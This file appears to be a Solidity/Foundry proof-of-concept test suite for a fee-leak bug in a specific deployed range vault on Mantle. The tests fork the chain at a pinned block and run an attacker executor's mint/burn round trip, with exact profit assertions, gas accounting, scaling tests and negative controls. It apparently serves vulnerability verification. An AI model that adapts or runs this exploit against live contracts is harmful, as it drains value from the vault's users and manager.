// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "forge-std/Test.sol";
import {SkateFeeLeakExecutor, IRangeVaultLike, IERC20Like} from "../src/SkateFeeLeakExecutor.sol";

/// @notice Pinned live-fork verification and independent negative controls for EX-45.
/// Run:
///   MANTLE_RPC_URL=<public-or-private-url> forge test --match-contract SkateForkControls -vv
contract SkateForkControls is Test {
    uint256 constant PINNED_BLOCK = 104884369;
    uint256 constant GAS_PRICE = 50_001_000_000; // Mantle gas price at pin (0.000000050001 MNT/gas)
    uint256 constant USDT_USD_1E18 = 0.99897e18; // DefiLlama 2026-12-22
    uint256 constant WMNT_USD_1E18 = 0.1915e18;  // DefiLlama 2026-12-22 (MNT)

    address constant VAULT = 0x9cB639eB1320552B3f5a288549A5b6aB0BE9623B;
    address constant USDT = 0x201EBa5CC46D216Ce6DC03F6a759e8E766e956aE;
    address constant WMNT = 0x78c1b0C915c4FAA5FffA6CAbf0219DA63d7f4cb8;
    address constant MANAGER = 0x84b43ce5fB1FAF013181FEA96ffA4af6179e396a;
    address constant ATTACKER = address(0xBEEF);

    function setUp() public {
        vm.createSelectFork(vm.envString("MANTLE_RPC_URL"), PINNED_BLOCK);
        vm.txGasPrice(GAS_PRICE);
    }

    function _usd1e18(uint256 usdtUnits, uint256 wmntWei) internal pure returns (uint256) {
        return (usdtUnits * USDT_USD_1E18) / 1e6 + (wmntWei * WMNT_USD_1E18) / 1e18;
    }

    struct RunResult {
        uint256 profitX;
        uint256 profitY;
        uint256 gasDeploy;
        uint256 gasApprove;
        uint256 gasExecute;
    }

    function _run(uint256 mult, address actor) internal returns (RunResult memory r) {
        uint256 supply = IRangeVaultLike(VAULT).totalSupply();
        uint256 mintAmount = supply * mult;
        (uint256 ux, uint256 uy) = IRangeVaultLike(VAULT).getUnderlyingBalances();
        uint256 needX = (ux * mintAmount + supply - 1) / supply;
        uint256 needY = (uy * mintAmount + supply - 1) / supply;

        // Fund the actor with exact required capital (+1 unit buffer for rounding) using deal cheatcode.
        deal(USDT, actor, needX + 10);
        deal(WMNT, actor, needY + 10);
        uint256 x0 = IERC20Like(USDT).balanceOf(actor);
        uint256 y0 = IERC20Like(WMNT).balanceOf(actor);

        vm.startPrank(actor);
        uint256 g0 = gasleft();
        SkateFeeLeakExecutor exec = new SkateFeeLeakExecutor();
        r.gasDeploy = g0 - gasleft();

        g0 = gasleft();
        IERC20Like(USDT).approve(address(exec), type(uint256).max);
        IERC20Like(WMNT).approve(address(exec), type(uint256).max);
        r.gasApprove = g0 - gasleft();

        g0 = gasleft();
        exec.execute(VAULT, USDT, WMNT, mintAmount, 1, 1);
        r.gasExecute = g0 - gasleft();
        vm.stopPrank();

        uint256 x1 = IERC20Like(USDT).balanceOf(actor);
        uint256 y1 = IERC20Like(WMNT).balanceOf(actor);
        r.profitX = x1 - x0;
        r.profitY = y1 - y0;
    }

    function _runRaw(uint256 mult, address actor) internal returns (int256 profitX, int256 profitY) {
        uint256 supply = IRangeVaultLike(VAULT).totalSupply();
        uint256 mintAmount = supply * mult;
        (uint256 ux, uint256 uy) = IRangeVaultLike(VAULT).getUnderlyingBalances();
        uint256 needX = (ux * mintAmount + supply - 1) / supply;
        uint256 needY = (uy * mintAmount + supply - 1) / supply;
        deal(USDT, actor, needX + 10);
        deal(WMNT, actor, needY + 10);
        uint256 x0 = IERC20Like(USDT).balanceOf(actor);
        uint256 y0 = IERC20Like(WMNT).balanceOf(actor);
        vm.startPrank(actor);
        IERC20Like(USDT).approve(VAULT, type(uint256).max);
        IERC20Like(WMNT).approve(VAULT, type(uint256).max);
        IRangeVaultLike(VAULT).mint(mintAmount, [type(uint256).max, type(uint256).max]);
        uint256 shares = IRangeVaultLike(VAULT).balanceOf(actor);
        IRangeVaultLike(VAULT).burn(shares, [uint256(0), uint256(0)]);
        vm.stopPrank();
        profitX = int256(IERC20Like(USDT).balanceOf(actor)) - int256(x0);
        profitY = int256(IERC20Like(WMNT).balanceOf(actor)) - int256(y0);
    }

    function test_exploit_mult1_pinned() public {
        (uint256 ux, uint256 uy) = IRangeVaultLike(VAULT).getUnderlyingBalances();
        (uint256 feeX, uint256 feeY) = IRangeVaultLike(VAULT).getCurrentFees();
        uint256 mbX0 = IRangeVaultLike(VAULT).performanceFee(); // sanity read
        emit log_named_uint("pin_block", PINNED_BLOCK);
        emit log_named_uint("underlying_X_units6", ux);
        emit log_named_uint("underlying_Y_wei18", uy);
        emit log_named_uint("netFees_X_units6", feeX);
        emit log_named_uint("netFees_Y_wei18", feeY);
        emit log_named_uint("performanceFee_bps", mbX0);
        emit log_named_uint("paused_01", IRangeVaultLike(VAULT).paused() ? 1 : 0);
        emit log_named_uint("totalSupply", IRangeVaultLike(VAULT).totalSupply());

        uint256 mbxBefore = _managerBalanceX();
        uint256 mbyBefore = _managerBalanceY();
        emit log_named_uint("managerBalanceX_before", mbxBefore);
        emit log_named_uint("managerBalanceY_before", mbyBefore);
        emit log_named_uint("vaultTokenXBalance_before", IERC20Like(USDT).balanceOf(VAULT));
        emit log_named_uint("vaultTokenYBalance_before", IERC20Like(WMNT).balanceOf(VAULT));
        // Strict-inequality guard (V-RMV-VUL-004) is not reachable at this state: balance > managerBalance.
        assertGt(IERC20Like(USDT).balanceOf(VAULT), mbxBefore, "X equality not reachable");
        assertGt(IERC20Like(WMNT).balanceOf(VAULT), mbyBefore, "Y equality not reachable");

        RunResult memory r = _run(1, ATTACKER);
        emit log_named_uint("profit_X_units6", r.profitX);
        emit log_named_uint("profit_Y_wei18", r.profitY);
        uint256 grossUsd = _usd1e18(r.profitX, r.profitY);
        uint256 totalGas = r.gasDeploy + r.gasApprove + r.gasExecute;
        uint256 gasUsd = (totalGas * GAS_PRICE * WMNT_USD_1E18) / 1e18;
        emit log_named_uint("profit_gross_usd_1e18", grossUsd);
        emit log_named_uint("gas_deploy", r.gasDeploy);
        emit log_named_uint("gas_approve_x2", r.gasApprove);
        emit log_named_uint("gas_execute_mint_burn", r.gasExecute);
        emit log_named_uint("gas_total", totalGas);
        emit log_named_uint("gas_usd_1e18", gasUsd);
        emit log_named_uint("net_after_gas_usd_1e18", grossUsd > gasUsd ? grossUsd - gasUsd : 0);

        // Exact leak arithmetic: f=1/2 of 10% of gross fees.
        assertEq(r.profitX, 36685, "X profit mismatch vs exact deployed run");
        assertEq(r.profitY, 66895096716978363, "Y profit mismatch vs exact deployed run");
        assertEq(IRangeVaultLike(VAULT).balanceOf(ATTACKER), 0, "shares left");
        (uint256 fX, uint256 fY) = IRangeVaultLike(VAULT).getCurrentFees();
        assertEq(fX, 0, "fees not zeroed");
        assertEq(fY, 0, "fees not zeroed");
        // Manager old balance is not stolen: managerBalance only increases by the 10% performance fee.
        uint256 mbxAfter = _managerBalanceX();
        uint256 mbyAfter = _managerBalanceY();
        emit log_named_uint("managerBalanceX_after", mbxAfter);
        emit log_named_uint("managerBalanceY_after", mbyAfter);
        assertGt(mbxAfter, mbxBefore, "manager balance should increase by perf fee");
        assertGt(mbyAfter, mbyBefore, "manager balance should increase by perf fee");
        assertGt(grossUsd, gasUsd, "not net positive after gas on-chain");
    }

    function test_mult12_budget_optimal() public {
        RunResult memory r = _run(12, ATTACKER);
        uint256 grossUsd = _usd1e18(r.profitX, r.profitY);
        uint256 totalGas = r.gasDeploy + r.gasApprove + r.gasExecute;
        uint256 gasUsd = (totalGas * GAS_PRICE * WMNT_USD_1E18) / 1e18;
        emit log_named_uint("mult12_profit_X", r.profitX);
        emit log_named_uint("mult12_profit_Y", r.profitY);
        emit log_named_uint("mult12_profit_gross_usd_1e18", grossUsd);
        emit log_named_uint("mult12_gas_total", totalGas);
        emit log_named_uint("mult12_net_after_gas_usd_1e18", grossUsd > gasUsd ? grossUsd - gasUsd : 0);
        assertGt(grossUsd, gasUsd, "mult12 not net positive after gas");
        assertGt(r.profitX, 36685, "mult12 should exceed mult1");
    }

    function test_negative_second_cycle_zero_fee() public {
        RunResult memory first = _run(1, ATTACKER);
        assertGt(first.profitX, 0);
        (uint256 fX, uint256 fY) = IRangeVaultLike(VAULT).getCurrentFees();
        assertEq(fX, 0);
        assertEq(fY, 0);
        // Second mint->burn round trip collects no new fees; it must not be profitable.
        (int256 px, int256 py) = _runRaw(1, address(0xCAFE));
        emit log_named_int("second_cycle_profit_X", px);
        emit log_named_int("second_cycle_profit_Y", py);
        assertLe(px, 0, "second cycle X should not be positive");
        assertLe(py, 0, "second cycle Y should not be positive");
    }

    function test_negative_manager_collect_same_leak() public {
        // Collecting the manager's pre-existing balance (186.43 USDT + 167.16 WMNT) does not change
        // the leak size: the bug only leaks the new performance fee on fees collected during burn().
        vm.prank(MANAGER);
        (bool ok,) = VAULT.call(abi.encodeWithSignature("collectManager()"));
        assertTrue(ok, "collectManager prank failed");
        assertEq(_managerBalanceX(), 0);
        assertEq(_managerBalanceY(), 0);
        RunResult memory r = _run(1, ATTACKER);
        emit log_named_uint("post_collect_profit_X", r.profitX);
        emit log_named_uint("post_collect_profit_Y", r.profitY);
        assertEq(r.profitX, 36685, "leak should be identical after manager collect");
        assertEq(r.profitY, 66895096716978363, "leak should be identical after manager collect");
    }

    function test_negative_fees_already_pulled_no_profit() public {
        // Simulate the fixed/cleared state: manager pulls fees first (updateFees triggers _pullFeeFromPool),
        // so burn() collects zero new fees and the round trip returns principal only.
        vm.prank(MANAGER);
        (bool ok,) = VAULT.call(abi.encodeWithSignature("updateFees(uint16,uint16)", uint16(0), uint16(0)));
        assertTrue(ok, "updateFees prank failed");
        (uint256 fX, uint256 fY) = IRangeVaultLike(VAULT).getCurrentFees();
        emit log_named_uint("post_pull_feeX", fX);
        emit log_named_uint("post_pull_feeY", fY);
        assertEq(fX, 0);
        assertEq(fY, 0);
        (int256 px, int256 py) = _runRaw(1, ATTACKER);
        emit log_named_int("no_fee_profit_X", px);
        emit log_named_int("no_fee_profit_Y", py);
        assertLe(px, 0, "no fee -> no X profit");
        assertLe(py, 0, "no fee -> no Y profit");
    }

    function test_large_mult_cap_and_manager_solvency() public {
        // Test the theoretical f->1 cap (mult=1000 requires ~$38k capital) and verify that
        // pre-existing managerBalance is not stolen; only the new performance fee is leaked.
        uint256 mbXBefore = _managerBalanceX();
        uint256 mbYBefore = _managerBalanceY();
        RunResult memory r = _run(1000, ATTACKER);
        uint256 grossUsd = _usd1e18(r.profitX, r.profitY);
        emit log_named_uint("mult1000_profit_X", r.profitX);
        emit log_named_uint("mult1000_profit_Y", r.profitY);
        emit log_named_uint("mult1000_gross_usd_1e18", grossUsd);
        assertLt(grossUsd, 0.0995e18, "leak must stay below f=1 bound ~$0.0989");
        emit log_named_uint("mult1000_managerBalanceX_after", _managerBalanceX());
        emit log_named_uint("mult1000_managerBalanceY_after", _managerBalanceY());
        emit log_named_uint("mult1000_vaultBalX_after", IERC20Like(USDT).balanceOf(VAULT));
        emit log_named_uint("mult1000_vaultBalY_after", IERC20Like(WMNT).balanceOf(VAULT));
        assertGt(_managerBalanceX(), mbXBefore);
        assertGt(_managerBalanceY(), mbYBefore);
        // No further fee-based profit after fees are zeroed; a second full cycle cannot recover old manager balance.
        (int256 px, int256 py) = _runRaw(1, address(0xCAFE));
        emit log_named_int("post_large_second_cycle_X", px);
        emit log_named_int("post_large_second_cycle_Y", py);
        assertLe(px, 0);
        assertLe(py, 0);
    }

    function testFuzz_profit_positive_mult_1_to_12(uint256 mult) public {
        mult = bound(mult, 1, 12);
        RunResult memory r = _run(mult, ATTACKER);
        assertTrue(r.profitX > 0 && r.profitY > 0, "not both-token positive");
    }

    function _managerBalanceX() internal view returns (uint256 v) {
        (bool ok, bytes memory data) = VAULT.staticcall(abi.encodeWithSignature("managerBalanceX()"));
        require(ok, "mbx read");
        v = abi.decode(data, (uint256));
    }

    function _managerBalanceY() internal view returns (uint256 v) {
        (bool ok, bytes memory data) = VAULT.staticcall(abi.encodeWithSignature("managerBalanceY()"));
        require(ok, "mby read");
        v = abi.decode(data, (uint256));
    }
}
